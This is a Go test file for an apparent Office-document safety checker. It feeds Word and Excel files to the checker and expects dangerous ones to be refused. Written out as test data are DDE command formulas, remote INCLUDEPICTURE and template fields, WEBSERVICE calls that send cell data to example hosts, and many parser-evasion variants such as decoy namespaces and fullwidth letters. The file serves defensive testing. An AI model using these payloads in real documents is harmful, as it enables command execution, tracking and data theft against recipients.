package mcp

import (
	"archive/zip"
	"bytes"
	"strings"
	"testing"
	"time"
)

const okTypes = `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="bin" ContentType="application/octet-stream"/><Default Extension="docx" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document"/><Default Extension="png" ContentType="image/png"/><Default Extension="html" ContentType="text/html"/></Types>`

// docx is a minimal Word document with parts beside its main one.
func docx(t *testing.T, extra map[string]string) []byte {
	t.Helper()
	parts := map[string]string{"[Content_Types].xml": okTypes, "word/document.xml": `<w:document xmlns:w="w"><w:body/></w:document>`, "_rels/.rels": `<Relationships/>`}
	for k, v := range extra {
		parts[k] = v
	}
	return office(t, parts)
}

const (
	strictWordML = "http://purl.oclc.org/ooxml/wordprocessingml/main"
	wordML       = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
	markupCompat = "http://schemas.openxmlformats.org/markup-compatibility/2006"
)

func TestAnOfficeDocumentIsParsedNotSearched(t *testing.T) {
	t.Parallel()
	rel := func(attrs string) map[string]string {
		return map[string]string{"word/_rels/document.xml.rels": `<Relationships xmlns="r"><Relationship Id="r1" ` + attrs + `/></Relationships>`}
	}
	docWith := func(rootAttrs, body string) map[string]string {
		return map[string]string{"word/document.xml": `<w:document xmlns:w="` + wordML + `" xmlns:mc="` + markupCompat + `" xmlns:x="urn:decoy" ` +
			`xmlns:s="` + strictWordML + `" ` + rootAttrs + `><w:body><w:p>` + body + `</w:p></w:body></w:document>`}
	}
	doc := func(body string) map[string]string { return docWith(`mc:Ignorable="x"`, body) }
	begin := `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`
	end := `<w:r><w:fldChar w:fldCharType="end"/></w:r>`
	instr := func(s string) string { return `<w:r><w:instrText>` + s + `</w:instrText></w:r>` }
	inc := `INCLUDEPICTURE "https://e.example/t.png" \d`
	// A branch Word takes only if it knows a namespace, which for urn:decoy it doesn't.
	choice := func(s string) string {
		return `<mc:AlternateContent><mc:Choice Requires="x">` + s + `</mc:Choice><mc:Fallback/></mc:AlternateContent>`
	}
	utf16 := func(s string) string {
		var b strings.Builder
		b.WriteString("\xff\xfe")
		for _, r := range s {
			b.WriteRune(r)
			b.WriteByte(0)
		}
		return b.String()
	}
	chart := docx(t, nil)
	macroInside := docx(t, map[string]string{"word/vbaProject.bin": "x"})
	for name, c := range map[string]struct {
		extra map[string]string
		kept  bool
	}{
		"plain":                {nil, true},
		"part with no type":    {map[string]string{"word/media/a.emf": "data"}, false},
		"internal link":        {rel(`Type="http://x/image" Target="media/a.png"`), true},
		"hyperlink kept out":   {rel(`Type="http://x/hyperlink" TargetMode="External" Target="https://x.example"`), false},
		"single quotes":        {rel(`Type='http://x/image' TargetMode='External' Target='https://x.example'`), false},
		"character reference":  {rel(`Type="http://x/image" TargetMode="&#69;xternal" Target="https://x.example"`), false},
		"spaces":               {rel(`Type="http://x/image" TargetMode=" External " Target="https://x.example"`), false},
		"utf-16 rels":          {map[string]string{"word/_rels/document.xml.rels": utf16(`<Relationships><Relationship TargetMode="External"/></Relationships>`)}, false},
		"latin-1 declared":     {map[string]string{"word/_rels/document.xml.rels": `<?xml version="1.0" encoding="ISO-8859-1"?><Relationships/>`}, false},
		"invalid utf-8":        {map[string]string{"word/styles.xml": "<a>\xff</a>"}, false},
		"not xml":              {map[string]string{"word/styles.xml": "<a><b></a>"}, false},
		"dtd":                  {map[string]string{"word/styles.xml": `<!DOCTYPE a [<!ENTITY x "y">]><a/>`}, false},
		"ole object":           {rel(`Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/o.bin"`), false},
		"alt chunk":            {rel(`Type="http://x/aFChunk" Target="a.html"`), false},
		"compound file":        {map[string]string{"word/media/a.bin": "\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1rest"}, false},
		"embedded binary":      {map[string]string{"word/embeddings/oleObject1.bin": "data"}, false},
		"embedded workbook":    {map[string]string{"word/embeddings/Sheet.docx": string(chart)}, true},
		"embedded with macros": {map[string]string{"word/embeddings/Sheet.docx": string(macroInside)}, false},
		"macro":                {map[string]string{"word/vbaProject.bin": "x"}, false},
		"macro type":           {map[string]string{"[Content_Types].xml": strings.Replace(okTypes, "</Types>", `<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>`, 1)}, false},
		"control":              {map[string]string{"word/activeX/activeX1.xml": "<a/>"}, false},
		"include picture":      {doc(`<w:fldSimple w:instr=" INCLUDEPICTURE &quot;http://x.example/a.png&quot; \d"/>`), false},
		"split field": {doc(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DDE</w:instrText></w:r>` +
			`<w:r><w:instrText>AUTO c:\\x</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`), false},
		"page field":          {doc(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> PAGE </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`), true},
		"hyperlink field":     {doc(`<w:fldSimple w:instr="HYPERLINK \l &quot;link&quot;"/>`), true},
		"power query":         {map[string]string{"customXml/item1.xml": `<DataMashup xmlns="http://schemas.microsoft.com/DataMashup">AAA</DataMashup>`}, false},
		"dde link":            {map[string]string{"word/x.xml": `<ddeLink ddeService="cmd"/>`}, false},
		"database field":      {doc(`<w:fldSimple w:instr="DATABASE \d &quot;c:\\x.mdb&quot;"/>`), false},
		"math fraction":       {doc(`<m:oMath xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math"><m:f><m:num><m:r><m:t>a|b</m:t></m:r></m:num></m:f></m:oMath>`), true},
		"encrypted or oddity": {map[string]string{"word/../x.xml": "<a/>"}, false},
		// A decoy of a name the check reads, in a namespace Office is told to ignore,
		// before the one Office reads.
		"decoy instr": {doc(`<w:fldSimple xmlns:x="urn:decoy" x:instr="PAGE" w:instr=' INCLUDEPICTURE "https://e.example/t.png" \d '/>`), false},
		"decoy field start": {doc(`<w:r xmlns:x="urn:decoy"><w:fldChar x:fldCharType="none" w:fldCharType="begin"/></w:r><w:r><w:instrText>DDEAUTO c:\\x</w:instrText></w:r>` +
			`<w:r><w:fldChar w:fldCharType="end"/></w:r>`), false},
		"decoy rel":      {rel(`xmlns:x="urn:decoy" x:TargetMode="Internal" x:Type="urn:ok" Type="http://x/attachedTemplate" Target="https://e.example/t.dotm" TargetMode="External"`), false},
		"xml:TargetMode": {rel(`xml:TargetMode="Internal" Type="http://x/image" Target="https://e.example/a.png" TargetMode="External"`), false},
		"two types for one part": {map[string]string{"[Content_Types].xml": strings.Replace(okTypes, "</Types>",
			`<Override PartName="/word/x.bin" ContentType="application/xml"/><Override PartName="/word/x.bin" ContentType="application/octet-stream"/></Types>`, 1)}, false},
		"two defaults": {map[string]string{"[Content_Types].xml": strings.Replace(okTypes, "</Types>",
			`<Default Extension="bin" ContentType="application/xml"/><Default Extension="bin" ContentType="application/octet-stream"/></Types>`, 1)}, false},
		"escaped part name": {map[string]string{"[Content_Types].xml": strings.Replace(okTypes, "</Types>",
			`<Override PartName="/word/sheet%201.dat" ContentType="application/octet-stream"/></Types>`, 1)}, false},
		// Content Word skips, in a namespace the document marks ignorable or a branch it
		// doesn't take, that would end the field or put a harmless word first.
		"ignored field end":     {doc(begin + `<w:r><x:fldChar w:fldCharType="end"/></w:r>` + instr(inc) + end), false},
		"ignored instruction":   {doc(begin + `<w:r><x:instrText>PAGE </x:instrText><w:instrText>` + inc + `</w:instrText></w:r>` + end), false},
		"ignored word inside":   {doc(begin + `<w:r><w:instrText><x:j>PAGE </x:j>` + inc + `</w:instrText></w:r>` + end), false},
		"ignored wrapper's end": {doc(begin + `<x:wrap><w:r><w:fldChar w:fldCharType="end"/></w:r></x:wrap>` + instr(inc) + end), false},
		"branch's first word":   {doc(begin + choice(instr("PAGE ")) + instr(inc) + end), false},
		"branch's end":          {doc(begin + choice(end) + instr(inc) + end), false},
		"lone decoy type":       {doc(begin + `<w:r><w:fldChar x:fldCharType="end"/></w:r>` + instr(inc) + end), false},
		// A branch Word does take can hold half of the instruction.
		"half in a branch": {doc(begin + choice(instr("INCLUDEPIC")) + instr(`TURE "https://e.example/t.png"`) + end), false},
		// A page number in a text box, written once for each branch, is kept.
		"field in each branch": {doc(`<mc:AlternateContent><mc:Choice Requires="x">` + begin + instr(" PAGE ") + end + `</mc:Choice>` +
			`<mc:Fallback>` + begin + instr(" PAGE ") + end + `</mc:Fallback></mc:AlternateContent>`), true},
		"too many ways to read": {doc(begin + strings.Repeat(choice(instr("A")), officeMaxViews+1) + end), false},
		// Content Word reads without the element around it (mc:ProcessContent).
		"unwrapped instruction": {docWith(`mc:Ignorable="x" mc:ProcessContent="x:instrText"`,
			begin+`<w:r><w:instrText>INCLUDE<x:instrText>PIC</x:instrText>TURE "https://e.example/t.png"</w:instrText></w:r>`+end), false},
		"unwrapped field end": {docWith(`mc:Ignorable="x" mc:ProcessContent="x:fldChar"`,
			begin+instr("INCLUDEPIC")+`<x:fldChar x:fldCharType="end">`+instr(`TURE "https://e.example/t.png"`)+`</x:fldChar>`+end), false},
		"unwrapped word inside": {docWith(`mc:Ignorable="x" mc:ProcessContent="x:j"`,
			begin+`<w:r><w:instrText>INCLUDE<x:j>PIC</x:j>TURE "https://e.example/t.png"</w:instrText></w:r>`+end), false},
		// Word's strict namespace, marked ignorable in a transitional document.
		"strict decoy end":    {docWith(`mc:Ignorable="x s"`, begin+`<s:r><s:fldChar s:fldCharType="end"/></s:r>`+instr(inc)+end), false},
		"unqualified type":    {doc(begin + `<w:r><w:fldChar fldCharType="end"/></w:r>` + instr(inc) + end), false},
		"deleted instruction": {doc(begin + `<w:r><w:delInstrText>` + inc + `</w:delInstrText></w:r>` + end), false},
		"fields too deep":     {doc(strings.Repeat(begin, officeMaxFields+1)), false},
		// A field inside another makes part of its instruction, here its first word.
		"word from a field inside":    {doc(begin + begin + instr(`QUOTE "INCLUDE"`) + end + instr(`PICTURE "https://e.example/t.png"`) + end), false},
		"simple field makes the word": {doc(begin + `<w:fldSimple w:instr=" QUOTE INCLUDE "/>` + instr(`PICTURE "https://e.example/t.png"`) + end), false},
		"another document":            {doc(begin + instr(` RD "https://e.example/a.docx" `) + end), false},
		// Ordinary fields inside fields: a footer's page count less one, an IF on a
		// page number, a table of contents whose result holds page references.
		"pages less one": {doc(begin + instr(" = ") + begin + instr(" NUMPAGES ") + end + instr(" - 1 ") + end), true},
		"if on a page":   {doc(begin + instr("IF") + begin + instr("PAGE") + end + instr(` = 1 "a" "b"`) + end), true},
		"contents": {doc(begin + instr(` TOC \o "1-3" \h `) + `<w:r><w:fldChar w:fldCharType="separate"/></w:r>` +
			begin + instr(` PAGEREF _Toc1 \h `) + end + end), true},
		"field after the word": {doc(begin + instr(`IF `) + begin + instr(`MERGEFIELD a`) + end + instr(` = 1 "x" "y"`) + end), true},
		"soft hyphen":          {doc(begin + instr("INC\u00adLUDEPICTURE \"https://e.example/t.png\"") + end), false},
		"fullwidth":            {doc(begin + instr("ＩＮＣＬＵＤＥＰＩＣＴＵＲＥ \"https://e.example/t.png\"") + end), false},
		// An equation's fraction (m:f) is no formula, transitional or strict.
		"fraction": {doc(`<m:oMath xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math"><m:f><m:num><m:r><m:t>1</m:t></m:r></m:num></m:f></m:oMath>`), true},
		"strict fraction": {map[string]string{"word/document.xml": `<w:document xmlns:w="` + strictWordML + `"><w:body><w:p>` +
			`<m:oMath xmlns:m="http://purl.oclc.org/ooxml/officeDocument/math"><m:f><m:num><m:r><m:t>1</m:t></m:r></m:num></m:f></m:oMath></w:p></w:body></w:document>`}, true},
		// Names in other namespaces that aren't read are no one's concern.
		"ids in two namespaces": {doc(`<w:bookmarkStart xmlns:x="urn:x" w:id="0" x:id="1" w:name="a"/>`), true},
	} {
		ext, why := officeKind(docx(t, c.extra))
		if (ext == ".docx") != c.kept || (why == "") != c.kept {
			t.Errorf("%s: kept as %q, %q", name, ext, why)
		}
	}
}

// x14List is a sheet with a list validation whose source is f, as Excel 2010 and
// later write one that points at another sheet.
func x14List(f string) map[string]string {
	return map[string]string{"xl/worksheets/sheet1.xml": `<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/>` +
		`<extLst><ext uri="{CCE6A557-97BC-4b89-ADB6-D9C93CAAB3DF}" xmlns:x14="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main">` +
		`<x14:dataValidations count="1" xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><x14:dataValidation type="list">` +
		`<x14:formula1><xm:f>` + f + `</xm:f></x14:formula1><xm:sqref>B2:B20</xm:sqref></x14:dataValidation></x14:dataValidations></ext></extLst></worksheet>`}
}

func TestAWorkbookThatReachesOutIsNotKept(t *testing.T) {
	t.Parallel()
	book := func(extra map[string]string) []byte {
		parts := map[string]string{"[Content_Types].xml": okTypes, "xl/workbook.xml": `<workbook/>`}
		for k, v := range extra {
			parts[k] = v
		}
		return office(t, parts)
	}
	sheet := func(f string) map[string]string {
		return map[string]string{"xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c><f>` + f + `</f></c></row></sheetData></worksheet>`}
	}
	for name, c := range map[string]struct {
		extra map[string]string
		kept  bool
	}{
		"sum":                  {sheet("SUM(A1:A3)"), true},
		"dde":                  {sheet(`cmd|' /c calc'!A0`), false},
		"web service":          {sheet(`WEBSERVICE("http://x.example")`), false},
		"external":             {map[string]string{"xl/externalLinks/externalLink1.xml": "<externalLink/>"}, false},
		"connection":           {map[string]string{"xl/connections.xml": "<connections/>"}, false},
		"macro sheet":          {map[string]string{"xl/macrosheets/sheet1.xml": "<a/>"}, false},
		"split by a comment":   {sheet(`WEBSER<!--x-->VICE("http://x.example/"&amp;A1)`), false},
		"split by cdata":       {sheet(`cmd<![CDATA[|]]>' /c calc'!A0`), false},
		"image":                {sheet(`IMAGE("http://x.example/a.png")`), false},
		"sheet elsewhere":      {map[string]string{"data/s1.xml": `<worksheet><sheetData><row><c><f>WEBSERVICE("http://x")</f></c></row></sheetData></worksheet>`}, false},
		"defined name":         {map[string]string{"xl/workbook.xml": `<workbook><definedNames><definedName name="x">WEBSERVICE("http://x")</definedName></definedNames></workbook>`}, false},
		"conditional format":   {map[string]string{"xl/worksheets/sheet1.xml": `<worksheet><conditionalFormatting><cfRule><formula>WEBSERVICE("http://x")</formula></cfRule></conditionalFormatting></worksheet>`}, false},
		"validation":           {map[string]string{"xl/worksheets/sheet1.xml": `<worksheet><dataValidations><dataValidation><formula1>WEBSERVICE("http://x")</formula1></dataValidation></dataValidations></worksheet>`}, false},
		"web add-in":           {map[string]string{"xl/_rels/workbook.xml.rels": `<Relationships><Relationship Id="r1" Type="http://schemas.microsoft.com/office/2011/relationships/webextension" Target="webextensions/webextension1.xml"/></Relationships>`}, false},
		"two main parts":       {map[string]string{"word/document.xml": "<a/>"}, false},
		"rtd with a space":     {sheet(`RTD ("p",,"x")`), false},
		"stock history":        {sheet(`_xlfn.STOCKHISTORY("MSFT",TODAY())`), false},
		"table column":         {map[string]string{"xl/tables/table1.xml": `<table><tableColumns><tableColumn id="1" name="a"><calculatedColumnFormula>WEBSERVICE("http://x.example")</calculatedColumnFormula></tableColumn></tableColumns></table>`}, false},
		"pivot field":          {map[string]string{"xl/pivotCache/pivotCacheDefinition1.xml": `<pivotCacheDefinition><cacheFields><cacheField name="f" formula="WEBSERVICE(&quot;http://x&quot;)"/></cacheFields></pivotCacheDefinition>`}, false},
		"list from a sheet":    {x14List(`Lists!$A$1:$A$5`), true},
		"list from the web":    {x14List(`WEBSERVICE("http://x.example")`), false},
		"list with a decoy":    {x14List(`Lists!$A$1</xm:f><xm:f>WEBSERVICE("http://x.example")`), false},
		"escaped name":         {sheet(`WEB_x0053_ERVICE("http://x.example")`), false},
		"escaped bar":          {sheet(`cmd_x007C_' /c calc'!A0`), false},
		"image passed by name": {sheet(`_xlfn.MAP(A1:A2,_xlfn.IMAGE)`), false},
		"other workbook":       {sheet(`'https://e.example/[Book1.xlsx]Sheet1'!A1`), false},
		"threshold": {map[string]string{"xl/worksheets/sheet1.xml": `<worksheet><conditionalFormatting sqref="A1"><cfRule type="colorScale" priority="1"><colorScale>` +
			`<cfvo type="formula" val="LEN(WEBSERVICE(&quot;http://e.example/&quot;))"/><cfvo type="max"/></colorScale></cfRule></conditionalFormatting></worksheet>`}, false},
		// What Excel takes as a string, a sheet's or a column's name can hold a quote,
		// so omni reads all of a formula: words that only mention a call are refused
		// too, which is the safe side.
		"a call in words":    {sheet(`"Call (212) 555-0100"`), false},
		"hidden by a quote":  {sheet(`'a"'!A1+_xlfn.WEBSERVICE(B1)+'a"'!A1`), false},
		"a bar behind quote": {sheet(`'a"'!A1+cmd|'/c calc'!A0+'a"'!A1`), false},
		"passed by name":     {sheet(`_xlfn.LET(f,_xlfn.WEBSERVICE,f("http://x"))`), false},
		"rtd by name":        {sheet(`_xlfn.MAP(A1:A3,RTD)`), false},
		"an escaped quote":   {sheet(`_x0022_&_xlfn.WEBSERVICE(B1)&_x0022_`), false},
		"a decoy threshold": {map[string]string{"xl/worksheets/sheet1.xml": `<worksheet xmlns:x="urn:decoy"><conditionalFormatting sqref="A1"><cfRule type="colorScale" priority="1"><colorScale>` +
			`<cfvo x:type="num" type="formula" val="LEN(WEBSERVICE(A1))"/><cfvo type="max"/></colorScale></cfRule></conditionalFormatting></worksheet>`}, false},
		"call by name":          {sheet(`_xlfn.LET(f,REGISTER.ID,f("k","w"))`), false},
		"fullwidth":             {sheet(`ＷＥＢＳＥＲＶＩＣＥ(B1)`), false},
		"a workbook's csv":      {sheet(`'\\srv\share\[Book.csv]Sheet1'!A1`), false},
		"a book after a path":   {sheet(`'http://x/[Book]Sheet1'!A1`), false},
		"a workbook by path":    {sheet(`'http://e.example/Book.xlsx'!Total`), false},
		"a workbook by name":    {sheet(`Book.xlsx!Total`), false},
		"a share, no extension": {sheet(`'\\srv\share\Book'!Total`), false},
		"a web csv":             {sheet(`SUM('http://e.example/Book.csv?web=1'!A1:A3)`), false},
		"a drive's ods":         {sheet(`'C:\x\Book.ods'!A1`), false},
		"a quoted sheet":        {sheet(`SUM('My Sheet''s data'!A1:A3)`), true},
		"a path in words":       {sheet(`IF(A1="C:\x\y",1,0)+'Other'!A1`), true},
		"image by name":         {sheet(`_xlfn.LET(f,IMAGE,f("http://e.example/i.png"))`), false},
		"rtd with its prefix":   {sheet(`_xlfn.MAP(A1:A3,_xlfn.RTD)`), false},
		"a long s":              {sheet(`WEBſERVICE("http://e.example")`), false},
		"a numbered threshold": {map[string]string{"xl/worksheets/sheet1.xml": `<worksheet><conditionalFormatting sqref="A1"><cfRule type="colorScale" priority="1"><colorScale>` +
			`<cfvo type="num" val="LEN(_xlfn.WEBSERVICE(&quot;http://e.example/&quot;))"/><cfvo type="max"/></colorScale></cfRule></conditionalFormatting></worksheet>`}, false},
		"a sum":                  {sheet(`SUM(Sheet2!A1:A3)*2`), true},
		"a range of columns":     {sheet(`SUM(Table1[[#This Row],[Start]:[End]])`), true},
		"a file's name in words": {sheet(`IF(A1="report.xlsx",1,0)+Sheet2!A1`), true},
		"rows of a table":        {sheet(`SUM(Table1[[#This Row],[Qty]])`), true},
		"a column name":          {sheet(`Table1[@Price]*Table1[@Qty]`), true},
		// An element inside a formula, which would end or restart what omni reads of it.
		"element inside": {sheet(`WEBSERVICE("http://x.example")<x:f xmlns:x="urn:decoy"/>`), false},
		"formula inside": {sheet(`WEBSERVICE("http://x.example")<formula></formula>`), false},
	} {
		ext, why := officeKind(book(c.extra))
		if (ext == ".xlsx") != c.kept || (why == "") != c.kept {
			t.Errorf("%s: kept as %q, %q", name, ext, why)
		}
	}
}

// A part too large to check, or one that inflates far past its stored size, is
// refused rather than passed unread.
func TestAnOfficePartTooLargeToReadIsRefused(t *testing.T) {
	t.Parallel()
	var b bytes.Buffer
	w := zip.NewWriter(&b)
	for name, body := range map[string]string{"[Content_Types].xml": okTypes, "word/document.xml": "<w:document/>"} {
		f, _ := w.Create(name)
		f.Write([]byte(body))
	}
	f, _ := w.Create("word/_rels/document.xml.rels")
	// Past the bound, a relationship to elsewhere that a capped read would miss.
	f.Write([]byte("<Relationships>" + strings.Repeat(" ", int(officeMaxXML)) + `<Relationship TargetMode="External"/></Relationships>`))
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	if ext, why := officeKind(b.Bytes()); ext != "" || why == "" {
		t.Errorf("kept as %q", ext)
	}
}

// A part whose fields would cost too much to follow every way Word may read them is
// refused as too large, quickly, whatever its shape: here a field whose first word
// never settles, inside many others, beside an element Word may skip over and over.
func TestAPartTooCostlyToFollowIsRefused(t *testing.T) {
	t.Parallel()
	begin := `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`
	instr := func(s string) string { return `<w:r><w:instrText>` + s + `</w:instrText></w:r>` }
	long := strings.Repeat("A", 64)
	body := strings.Repeat(begin+instr(long+" "), officeMaxFields-3) + begin + instr("P") +
		`<x:a>` + instr("B") + `</x:a><x:a>` + instr("C") + `</x:a>` + instr(" ") + begin + `<x:a>` + instr("X") + `</x:a>`
	unit := `<x:a><w:instrText> </w:instrText></x:a>`
	body += strings.Repeat(unit, (4<<20)/len(unit))
	part := `<w:document xmlns:w="` + wordML + `" xmlns:mc="` + markupCompat + `" xmlns:x="urn:decoy" mc:Ignorable="x"><w:body><w:p>` + body + `</w:p></w:body></w:document>`
	if _, why := officeKind(docx(t, map[string]string{"word/document.xml": part})); why != whyLarge {
		t.Fatalf("a part with fields too costly to follow: %q, want %q", why, whyLarge)
	}
}

// Reading a formula for another workbook costs in step with its length, however
// many brackets or extensions it holds.
func TestAFormulaOfBracketsIsReadQuickly(t *testing.T) {
	t.Parallel()
	for _, f := range []string{strings.Repeat("[", 400<<10) + "]", strings.Repeat(".xl", 200<<10) + "!"} {
		start := time.Now()
		reachingFormula(f)
		if d := time.Since(start); d > 2*time.Second {
			t.Fatalf("a %d-byte formula took %v", len(f), d)
		}
	}
}
